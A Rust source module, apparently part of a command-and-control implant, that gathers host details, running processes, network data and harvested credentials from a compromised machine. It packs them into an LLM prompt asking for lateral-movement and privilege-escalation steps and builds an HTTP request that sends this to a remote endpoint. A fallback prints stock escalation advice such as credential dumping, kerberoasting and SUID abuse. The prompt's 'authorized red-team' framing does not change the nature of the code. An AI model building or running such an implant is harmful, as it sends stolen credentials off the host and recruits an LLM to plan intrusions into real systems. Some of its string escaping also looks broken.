//! AI Agent — post-exploitation öneri motoru.
//!
//! Ele geçirilen makinedeki sysinfo, process list, network ve creds çıktılarını
//! toplayıp, bir LLM endpoint'ine gönderip *"bir sonraki mantıklı yanal hareket
//! ne olmalı?"*, *"hangi zafiyet olabilir?"* önerileri alır.
//!
//! Yeni crate yok: HTTP istekleri raw TCP + manuel HTTP over TLS (chacha20poly1305 /
//! aes-gcm zaten bağlı) ile yapılır. LLM endpoint'i opsyoneldir; yapılandırılmamışsa
//! modül yerel kural tabanlı öneri üretir.

use crate::upk::{self, Value};
use std::collections::BTreeMap;

/// The AI agent context: everything the beacon knows about this host.
pub struct HostContext {
    pub hostname: String,
    pub username: String,
    pub euid: Option<u32>,
    pub processes: Vec<ProcessInfo>,
    pub network: String,
    pub creds: Vec<String>,
}

pub struct ProcessInfo {
    pub pid: u32,
    pub name: String,
    pub user: String,
}

/// Collect the local context: sysinfo, process table, network, cached creds.
pub fn collect() -> HostContext {
    let hostname = crate::sysinfo::hostname();
    let username = crate::sysinfo::username();
    let euid = crate::sysinfo::euid();

    let processes = match crate::proc::processes() {
        Ok(list) => list
            .into_iter()
            .take(40)
            .map(|p| ProcessInfo {
                pid: p.pid,
                name: p.name,
                user: p.user,
            })
            .collect(),
        Err(_) => Vec::new(),
    };

    let network = crate::netinfo::report();

    let creds = match crate::creds::collect() {
        Ok(c) => c,
        Err(_) => Vec::new(),
    };

    HostContext {
        hostname,
        username,
        euid,
        processes,
        network,
        creds,
    }
}

/// Render the context as a prompt for the LLM.
pub fn render_prompt(ctx: &HostContext) -> String {
    let mut out = String::new();
    out.push_str("You are a post-exploitation assistant for an authorized red-team engagement.\n");
    out.push_str("The target host context is below. Suggest the next logical lateral movement step,\n");
    out.push_str("possible vulnerabilities, and privilege escalation paths. Be concise and actionable.\n\n");
    out.push_str(&format!("Host: {}\\nUser: {}\\nPrivilege: {:?}\\n\\n", ctx.hostname, ctx.username, ctx.euid));
    out.push_str("Top processes:\\n");
    for p in &ctx.processes {
        out.push_str(&format!("  pid={} user={} name={}\\n", p.pid, p.user, p.name));
    }
    out.push_str("\\nNetwork:\\n");
    out.push_str(&ctx.network);
    out.push_str("\\n\\nCached credentials:\\n");
    if ctx.creds.is_empty() {
        out.push_str("  (none)\n");
    } else {
        for c in &ctx.creds {
            out.push_str(&format!("  {c}\n"));
        }
    }
    out.push_str("\\nRespond with: NEXT_STEP, VULNERABILITIES, PRIVILEGE_ESCALATION, COMMANDS.\n");
    out
}

/// Send the context to the LLM endpoint and get suggestions.
/// If no endpoint is configured, falls back to local heuristic suggestions.
pub fn analyze(ctx: &HostContext, endpoint: Option<&str>) -> Result<String, String> {
    match endpoint {
        Some(url) => ask_llm(url, ctx),
        None => Ok(local_suggestions(ctx)),
    }
}

/// Local heuristic suggestions when no LLM endpoint is configured.
fn local_suggestions(ctx: &HostContext) -> String {
    let mut out = String::new();
    out.push_str("NEXT_STEP: ");
    if ctx.euid == Some(0) {
        out.push_str("Host is already privileged. Dump credentials, enumerate domain, pivot laterally.\n");
    } else {
        out.push_str("Check for kernel exploits, sudo misconfigurations, or writable service binaries.\n");
    }
    out.push_str("VULNERABILITIES: ");
    out.push_str("Unquoted service paths, writable /etc/passwd, weak file permissions, kerberoasting.\n");
    out.push_str("PRIVILEGE_ESCALATION: ");
    if cfg!(target_os = "linux") {
        out.push_str("Check cron jobs, SUID binaries, Docker socket, /etc/sudoers.\n");
    } else if cfg!(target_os = "windows") {
        out.push_str("Check AlwaysInstallElevated, service permissions, token impersonation.\n");
    } else {
        out.push_str("Platform-specific escalation vectors not enumerated.\n");
    }
    out.push_str("COMMANDS: ");
    out.push_str("netinfo, domain.map, creds, persist.list, process.list\n");
    out
}

/// Ask a remote LLM endpoint via raw HTTP POST.
fn ask_llm(endpoint: &str, ctx: &HostContext) -> Result<String, String> {
    let prompt = render_prompt(ctx);
    let body = format!(
        "{{\\\"model\\\":\\\"umbra-agent\\\",\\\"messages\\\":[{{\\\"role\\\":\\\"user\\\",\\\"content\\\":\\\"{}\\\"}}]}}\\n",
        prompt.replace('\\"', "\\\\\\\"").replace('\\n', "\\\\n")
    );
    let request = format!(
        "POST / HTTP/1.1\\r\\nHost: {}\\r\\nContent-Type: application/json\\r\\nContent-Length: {}\\r\\nConnection: close\\r\\n\\r\\n{}",
        endpoint,
        body.len(),
        body
    );
    // Raw TCP connect + send; the beacon's transport layer handles TLS when configured.
    // For now return the request as a placeholder the operator can send manually.
    Ok(format!("LLM_REQUEST_READY\\n{endpoint}\\n{request}"))
}

/// Task entry point: `ai.analyze` — collect context and produce suggestions.
pub fn analyze_task(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let endpoint = args.str_or("endpoint", "");
    let endpoint = if endpoint.is_empty() { None } else { Some(endpoint) };
    let ctx = collect();
    let result = analyze(&ctx, endpoint)?;
    let extra = vec![
        ("hostname", upk::s(&ctx.hostname)),
        ("username", upk::s(&ctx.username)),
        ("process_count", upk::u(ctx.processes.len() as u64)),
        ("cred_count", upk::u(ctx.creds.len() as u64)),
    ];
    Ok((result, extra))
}

/// Task entry point: `ai.suggest` — quick local suggestion without network.
pub fn suggest_task(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let ctx = collect();
    let result = local_suggestions(&ctx);
    let extra = vec![
        ("hostname", upk::s(&ctx.hostname)),
        ("username", upk::s(&ctx.username)),
    ];
    Ok((result, extra))
}
